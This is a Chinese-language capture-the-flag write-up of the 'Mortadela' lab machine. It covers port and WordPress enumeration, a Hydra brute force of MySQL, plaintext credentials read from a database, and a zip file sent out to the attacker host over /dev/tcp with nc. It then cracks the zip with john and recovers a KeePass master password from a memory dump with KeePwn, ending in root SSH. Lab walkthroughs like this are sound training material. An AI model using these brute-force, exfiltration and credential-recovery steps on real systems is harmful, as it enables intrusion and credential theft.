# TheHackersLabs-Mortadela

# Mortadela

![image](assets/image-20261225103901-wohkqqs.png)

# 信息搜集

使用namp -sn 向目录网段发送tcp数据包完成主机发现。主机地址为192.168.142.134

```bash
┌──(kali㉿kali)-[~]
└─$ nmap -sn 192.168.142.0/24
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-17 19:40 +0800
Nmap scan report for 192.168.142.1
Host is up (0.00019s latency).
MAC Address: 00:50:56:C0:00:08 (VMware)
Nmap scan report for 192.168.142.2
Host is up (0.000083s latency).
MAC Address: 00:50:56:ED:44:5E (VMware)
Nmap scan report for 192.168.142.134
Host is up (0.00014s latency).
MAC Address: 00:0C:29:D2:52:72 (VMware)
Nmap scan report for 192.168.142.254
Host is up (0.00013s latency).
MAC Address: 00:50:56:E8:32:35 (VMware)
Nmap scan report for 192.168.142.128
Host is up.
Nmap done: 256 IP addresses (5 hosts up) scanned in 2.91 seconds

```

使用nmap工具扫描端口，tcp端口开放22,80,3306 ，udp端口关闭

```bash
┌──(kali㉿kali)-[~]
└─$ nmap --min-rate 1000 -p- 192.168.142.134
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-17 19:40 +0800
Nmap scan report for 192.168.142.134
Host is up (0.00059s latency).
Not shown: 65532 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
3306/tcp open  mysql
MAC Address: 00:0C:29:D2:52:72 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 3.02 seconds
┌──(kali㉿kali)-[~]
└─$ nmap -sU -p22,80,3306 192.168.142.134
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-17 19:46 +0800
Nmap scan report for 192.168.142.134
Host is up (0.00074s latency).

PORT     STATE  SERVICE
22/udp   closed ssh
80/udp   closed http
3306/udp closed mysql
MAC Address: 00:0C:29:D2:52:72 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 0.77 seconds
```

使用rustscan联动nmap工具对靶机做更详细的探测

```bash

┌──(kali㉿kali)-[~]
└─$ rustscan -a 192.168.142.133 -- -A
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
You miss 100% of the ports you don't scan. - RustScan

[~] The config file is expected to be at "/home/kali/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'.
^C

┌──(kali㉿kali)-[~]
└─$ rustscan -a 192.168.142.134 -- -A
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Nmap? More like slowmap.🐢

[~] The config file is expected to be at "/home/kali/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'.
Open 192.168.142.134:22
Open 192.168.142.134:80
Open 192.168.142.134:3306
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -A" on ip 192.168.142.134
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-17 19:48 +0800
NSE: Loaded 158 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 19:48
Completed NSE at 19:48, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 19:48
Completed NSE at 19:48, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 19:48
Completed NSE at 19:48, 0.00s elapsed
Initiating ARP Ping Scan at 19:48
Scanning 192.168.142.134 [1 port]
Completed ARP Ping Scan at 19:48, 0.04s elapsed (1 total hosts)
Initiating Parallel DNS resolution of 1 host. at 19:48
Completed Parallel DNS resolution of 1 host. at 19:48, 0.50s elapsed
DNS resolution of 1 IPs took 0.50s. Mode: Async [#: 1, OK: 0, NX: 1, DR: 0, SF: 0, TR: 1, CN: 0]
Initiating SYN Stealth Scan at 19:48
Scanning 192.168.142.134 [3 ports]
Discovered open port 22/tcp on 192.168.142.134
Discovered open port 3306/tcp on 192.168.142.134
Discovered open port 80/tcp on 192.168.142.134
Completed SYN Stealth Scan at 19:48, 0.03s elapsed (3 total ports)
Initiating Service scan at 19:48
Scanning 3 services on 192.168.142.134
Completed Service scan at 19:48, 6.03s elapsed (3 services on 1 host)
Initiating OS detection (try #1) against 192.168.142.134
NSE: Script scanning 192.168.142.134.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 19:48
Completed NSE at 19:48, 0.32s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 19:48
Completed NSE at 19:48, 0.05s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 19:48
Completed NSE at 19:48, 0.00s elapsed
Nmap scan report for 192.168.142.134
Host is up, received arp-response (0.00053s latency).
Scanned at 2026-12-17 19:49:04 CST for 7s

PORT     STATE SERVICE REASON         VERSION
22/tcp   open  ssh     syn-ack ttl 64 OpenSSH 9.2p1 Debian 2+deb12u2 (protocol 2.0)
| ssh-hostkey:
|   256 aa:8d:e4:75:bc:f3:f8:5e:42:d0:ee:ca:e2:c4:0b:97 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBCv+zG8LVzE4Ej88gQLOyfc9WwWHB2zfB3A/DPiiihYeYD+CWtwwTdI8oPZF1yXg8qCwzbw81hhCovHESbXrEaI=
|   256 ae:fd:91:ef:42:71:cb:11:b9:66:97:bf:ec:5b:d6:4b (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIC5WjHTcCz/y7ILMqyKrV62BJGHC2dwfEFBPaLgLFwVf
80/tcp   open  http    syn-ack ttl 64 Apache httpd 2.4.57 ((Debian))
|_http-server-header: Apache/2.4.57 (Debian)
| http-methods:
|_  Supported Methods: OPTIONS HEAD GET POST
|_http-title: Apache2 Debian Default Page: It works
3306/tcp open  mysql   syn-ack ttl 64 MariaDB 5.5.5-10.11.6
| mysql-info:
|   Protocol: 10
|   Version: 5.5.5-10.11.6-MariaDB-0+deb12u1
|   Thread ID: 84
|   Capabilities flags: 63486
|   Some Capabilities: Support41Auth, IgnoreSigpipes, IgnoreSpaceBeforeParenthesis, SupportsTransactions, LongColumnFlag, FoundRows, Speaks41ProtocolOld, ODBCClient, DontAllowDatabaseTableColumn, SupportsLoadDataLocal, SupportsCompression, ConnectWithDatabase, Speaks41ProtocolNew, InteractiveClient, SupportsMultipleStatments, SupportsAuthPlugins, SupportsMultipleResults
|   Status: Autocommit
|   Salt: LS<sOn^l%p(p~K8ui.G[
|_  Auth Plugin Name: mysql_native_password
MAC Address: 00:0C:29:D2:52:72 (VMware)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
TCP/IP fingerprint:
OS:SCAN(V=7.99%E=4%D=12/17%OT=22%CT=%CU=38381%PV=Y%DS=1%DC=D%G=N%M=000C29%TM
OS:=6AEC5D88%P=x86_64-pc-linux-gnu)SEQ(SP=102%GCD=1%ISR=108%TI=Z%CI=Z%II=I%
OS:TS=A)OPS(O1=M5B4ST11NW7%O2=M5B4ST11NW7%O3=M5B4NNT11NW7%O4=M5B4ST11NW7%O5
OS:=M5B4ST11NW7%O6=M5B4ST11)WIN(W1=FE88%W2=FE88%W3=FE88%W4=FE88%W5=FE88%W6=
OS:FE88)ECN(R=Y%DF=Y%T=40%W=FAF0%O=M5B4NNSNW7%CC=Y%Q=)T1(R=Y%DF=Y%T=40%S=O%
OS:A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0
OS:%Q=)T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=Y%DF=Y%T=40%W=0%S
OS:=A%A=Z%F=R%O=%RD=0%Q=)T7(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)U1(R
OS:=Y%DF=N%T=40%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=Y%DFI=N
OS:%T=40%CD=S)

Uptime guess: 32.062 days (since Sun Oct  4 05:13:33 2026)
Network Distance: 1 hop
TCP Sequence Prediction: Difficulty=258 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE
HOP RTT     ADDRESS
1   0.53 ms 192.168.142.134

NSE: Script Post-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 19:49
Completed NSE at 19:49, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 19:49
Completed NSE at 19:49, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 19:49
Completed NSE at 19:49, 0.00s elapsed
Read data files from: /usr/share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.68 seconds
           Raw packets sent: 26 (1.938KB) | Rcvd: 18 (1.410KB)
```

没什么线索，那我们使用gobuster工具进行目录枚举

```bash
┌──(kali㉿kali)-[~]
└─$ gobuster dir -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -x php,html,txt -u 192.168.142.134
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.142.134
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Extensions:              php,html,txt
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
index.html           (Status: 200) [Size: 10701]
wordpress            (Status: 301) [Size: 322] [--> http://192.168.142.134/wordpress/]
server-status        (Status: 403) [Size: 280]
Progress: 882228 / 882228 (100.00%)
===============================================================
Finished
===============================================================
```

80端口存在于一个wordpres站点，那么我们使用wpscan工具对站点做更为详细的枚举

```bash
┌──(kali㉿kali)-[~]
└─$ wpscan --url  http://192.168.142.134/wordpress --enumerate u,vp --plugins-detection aggressive
_______________________________________________________________
         __          _______   _____
         \ \        / /  __ \ / ____|
          \ \  /\  / /| |__) | (___   ___  __ _ _ __ ®
           \ \/  \/ / |  ___/ \___ \ / __|/ _` | '_ \
            \  /\  /  | |     ____) | (__| (_| | | | |
             \/  \/   |_|    |_____/ \___|\__,_|_| |_|

         WordPress Security Scanner by the WPScan Team
                         Version 3.8.28
       Sponsored by Automattic - https://automattic.com/
       @_WPScan_, @ethicalhack3r, @erwan_lr, @firefart
_______________________________________________________________

[+] URL: http://192.168.142.134/wordpress/ [192.168.142.134]
[+] Started: Thu Dec 17 19:57:03 2026

Interesting Finding(s):

[+] Headers
 | Interesting Entry: Server: Apache/2.4.57 (Debian)
 | Found By: Headers (Passive Detection)
 | Confidence: 100%

[+] XML-RPC seems to be enabled: http://192.168.142.134/wordpress/xmlrpc.php
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%
 | References:
 |  - http://codex.wordpress.org/XML-RPC_Pingback_API
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_ghost_scanner/
 |  - https://www.rapid7.com/db/modules/auxiliary/dos/http/wordpress_xmlrpc_dos/
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_xmlrpc_login/
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_pingback_access/

[+] WordPress readme found: http://192.168.142.134/wordpress/readme.html
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%

[+] Upload directory has listing enabled: http://192.168.142.134/wordpress/wp-content/uploads/
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%

[+] The external WP-Cron seems to be enabled: http://192.168.142.134/wordpress/wp-cron.php
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 60%
 | References:
 |  - https://www.iplocation.net/defend-wordpress-from-ddos
 |  - https://github.com/wpscanteam/wpscan/issues/1299

[+] WordPress version 6.4.3 identified (Insecure, released on 2024-01-30).
 | Found By: Emoji Settings (Passive Detection)
 |  - http://192.168.142.134/wordpress/, Match: 'wp-includes\/js\/wp-emoji-release.min.js?ver=6.4.3'
 | Confirmed By: Meta Generator (Passive Detection)
 |  - http://192.168.142.134/wordpress/, Match: 'WordPress 6.4.3'

[i] The main theme could not be detected.

[+] Enumerating Vulnerable Plugins (via Aggressive Methods)
 Checking Known Locations - Time: 00:00:07 <========================================================> (7343 / 7343) 100.00% Time: 00:00:07
[+] Checking Plugin Versions (via Passive and Aggressive Methods)

[i] No plugins Found.

[+] Enumerating Users (via Passive and Aggressive Methods)
 Brute Forcing Author IDs - Time: 00:00:00 <============================================================> (10 / 10) 100.00% Time: 00:00:00

[i] User(s) Identified:

[+] mortadela
 | Found By: Author Id Brute Forcing - Author Pattern (Aggressive Detection)

[!] No WPScan API Token given, as a result vulnerability data has not been output.
[!] You can get a free API token with 25 daily requests by registering at https://wpscan.com/register

[+] Finished: Thu Dec 17 19:57:15 2026
[+] Requests Done: 7362
[+] Cached Requests: 38
[+] Data Sent: 2.146 MB
[+] Data Received: 1.057 MB
[+] Memory used: 227.957 MB
[+] Elapsed time: 00:00:11

```

枚举到一个mortadela 用户，尝试爆破密码失败。尝试对mysql 端口进行爆破

```bash
┌──(kali㉿kali)-[~]
└─$ sudo vim user.txt

┌──(kali㉿kali)-[~]
└─$ cat user.txt
root
mortadela

┌──(kali㉿kali)-[~]
└─$ hydra -L user.txt -P /usr/share/wordlists/rockyou.txt mysql://192.168.142.134  -I -u -f -e nsr
Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-17 20:01:07
[INFO] Reduced number of tasks to 4 (mysql does not like many parallel connections)
[WARNING] Restorefile (ignored ...) from a previous session found, to prevent overwriting, ./hydra.restore
[DATA] max 4 tasks per 1 server, overall 4 tasks, 28688804 login tries (l:2/p:14344402), ~7172201 tries per task
[DATA] attacking mysql://192.168.142.134:3306/
[3306][mysql] host: 192.168.142.134   login: root   password: cassandra
[STATUS] attack finished for 192.168.142.134 (valid pair found)
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-12-17 20:01:31

┌──(kali㉿kali)-[~]
└─$ hydra -L user.txt -P /usr/share/wordlists/rockyou.txt mysql://192.168.142.134  -I -u -f -e nsr
Hydra v9.7 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-17 20:01:07
[INFO] Reduced number of tasks to 4 (mysql does not like many parallel connections)
[WARNING] Restorefile (ignored ...) from a previous session found, to prevent overwriting, ./hydra.restore
[DATA] max 4 tasks per 1 server, overall 4 tasks, 28688804 login tries (l:2/p:14344402), ~7172201 tries per task
[DATA] attacking mysql://192.168.142.134:3306/
[3306][mysql] host: 192.168.142.134   login: root   password: cassandra
[STATUS] attack finished for 192.168.142.134 (valid pair found)
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-12-17 20:01:31
```

登录mysql后，成功拿到​`mortadela`的凭证

```bash
┌──(kali㉿kali)-[~]
└─$ mysql -uroot -h 192.168.142.134 --skip-ssl -p
Enter password:
Welcome to the MariaDB monitor.  Commands end with ; or \g.
Your MariaDB connection id is 7481
Server version: 10.11.6-MariaDB-0+deb12u1 Debian 12

Copyright (c) 2000, 2018, Oracle, MariaDB Corporation Ab and others.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

MariaDB [(none)]> show databases;
+--------------------+
| Database           |
+--------------------+
| confidencial       |
| information_schema |
| mysql              |
| performance_schema |
| sys                |
| wordpress          |
+--------------------+
6 rows in set (0.003 sec)

MariaDB [(none)]> use confidencial
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Database changed
MariaDB [confidencial]> show tables;
+------------------------+
| Tables_in_confidencial |
+------------------------+
| usuarios               |
+------------------------+
1 row in set (0.001 sec)

MariaDB [confidencial]> select * from usuarios;
+-----------+------------------+
| usuario   | contraseña       |
+-----------+------------------+
| mortadela | Juanikokukunero8 |
+-----------+------------------+
1 row in set (0.001 sec)
```

登录​`ssh`后，尝试常见提取手段后，均无果

```bash
mortadela@mortadela:~$ getcap -r / 2>/dev/null
mortadela@mortadela:~$ sudo -l
[sudo] contraseña para mortadela:
Lo siento, pruebe otra vez.
[sudo] contraseña para mortadela:
sudo: 1 incorrect password attempt
mortadela@mortadela:~$  find / -perm -u=s -type f 2>/dev/null
/usr/bin/chfn
/usr/bin/passwd
/usr/bin/umount
/usr/bin/mount
/usr/bin/su
/usr/bin/chsh
/usr/bin/newgrp
/usr/bin/sudo
/usr/bin/gpasswd
/usr/lib/openssh/ssh-keysign
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
mortadela@mortadela:~$ cat /etc/crontab
# /etc/crontab: system-wide crontab
# Unlike any other crontab you don't have to run the `crontab'
# command to install the new version when you edit this file
# and files in /etc/cron.d. These files also have username fields,
# that none of the other crontabs do.

SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

# Example of job definition:
# .---------------- minute (0 - 59)
# |  .------------- hour (0 - 23)
# |  |  .---------- day of month (1 - 31)
# |  |  |  .------- month (1 - 12) OR jan,feb,mar,apr ...
# |  |  |  |  .---- day of week (0 - 6) (Sunday=0 or 7) OR sun,mon,tue,wed,thu,fri,sat
# |  |  |  |  |
# *  *  *  *  * user-name command to be executed
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6    * * 7   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6    1 * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
#
```

在/opt 目录 有个 ​`muyconfidencial.zip`，解压需要密码

```bash
mortadela@mortadela:~$ cd /opt
mortadela@mortadela:/opt$ ls
muyconfidencial.zip
mortadela@mortadela:/opt$ unzip muyconfidencial.zip
Archive:  muyconfidencial.zip
[muyconfidencial.zip] Database.kdbx password:
```

拉到本地尝试去爆破

```bash
mortadela@mortadela:/opt$ cat muyconfidencial.zip > /dev/tcp/192.168.142.128/123

┌──(kali㉿kali)-[~]
└─$ sudo nc -lp 123 > a.zip

┌──(kali㉿kali)-[~]
└─$ zip2john a.zip > hash.txt
Created directory: /home/kali/.john
ver 1.0 efh 5455 efh 7875 a.zip/Database.kdbx PKZIP Encr: 2b chk, TS_chk, cmplen=2170, decmplen=2158, crc=DF3016BC ts=9D09 cs=9d09 type=0
ver 2.0 efh 5455 efh 7875 a.zip/KeePass.DMP PKZIP Encr: TS_chk, cmplen=93049937, decmplen=267519983, crc=52EC3DC7 ts=9D79 cs=9d79 type=8
NOTE: It is assumed that all files in each archive have the same password.
If that is not the case, the hash may be uncrackable. To avoid this, use
option -o to pick a file at a time.

┌──(kali㉿kali)-[~]
└─$ john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (PKZIP [32/64])
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
pinkgirl         (a.zip)
1g 0:00:00:00 DONE (2026-12-17 20:17) 33.33g/s 273066p/s 273066c/s 273066C/s 123456..whitetiger
Use the "--show" option to display all of the cracked passwords reliably
Session completed.

┌──(kali㉿kali)-[~]
└─$ john hash.txt --show
a.zip:pinkgirl::a.zip:Database.kdbx, KeePass.DMP:a.zip

1 password hash cracked, 0 left
```

在 KeePass 2.x（版本小于 2.54）中，当用户在解锁数据库的主密码输入框中输入字符时，KeePass 使用了自定义的 ​`ProtectedString`​ 和 ​`SecureEdit` 机制在内存中保护敏感数据。然而，由于 .NET Framework 处理字符串时内存分配的底层机制，每一个输入的字符在被转换为明文数组或内存块时，其周围的内存空间中会残留未被及时清零的 UTF-16 字符碎片

由于程序底层处理机制，密码的**第一个字符**通常无法在内存中找到残片。因此，我们需要利用工具提取出除首位外的所有字符，再通过暴力破解补全首位字符。使用 ​`KeePwn`​ 的 ​`parse_dump` 模块，将内存转储文件和数据库文件关联，自动进行碎片拼接和首位字符爆破：

```bash
┌──(kali㉿kali)-[/tools/KeePwn]
└─$ python3 KeePwn.py parse_dump -d ~/KeePass.DMP -b ~/Database.kdbx

[*] Searching for the master password in memory dump.. done!
[*] Found 16 candidates:
     ＿aritrini12345
     ＿Ïritrini12345
     ＿§ritrini12345
     ＿ñritrini12345
     ＿Dritrini12345
     ＿ritrini12345
     ＿\ritrini12345
     ＿#ritrini12345
     ＿yritrini12345
     ＿kritrini12345
     ＿9ritrini12345
     ＿;ritrini12345
     ＿Hritrini12345
     ＿[ritrini12345
     ＿ ritrini12345
     ＿fritrini12345

[+] Database.kdbx successfully unlocked using master password Maritrini12345
```

连接输入密码后就可以看到root的密码

![image](assets/image-20261217202833-5k190r6.png) 

```bash
┌──(kali㉿kali)-[~]
└─$ ssh root@192.168.142.134
root@192.168.142.134's password:
Linux mortadela 6.1.0-18-amd64 #1 SMP PREEMPT_DYNAMIC Debian 6.1.76-1 (2024-02-01) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
Last login: Tue Apr  2 19:05:52 2024 from 192.168.0.104
root@mortadela:~#
```

‍
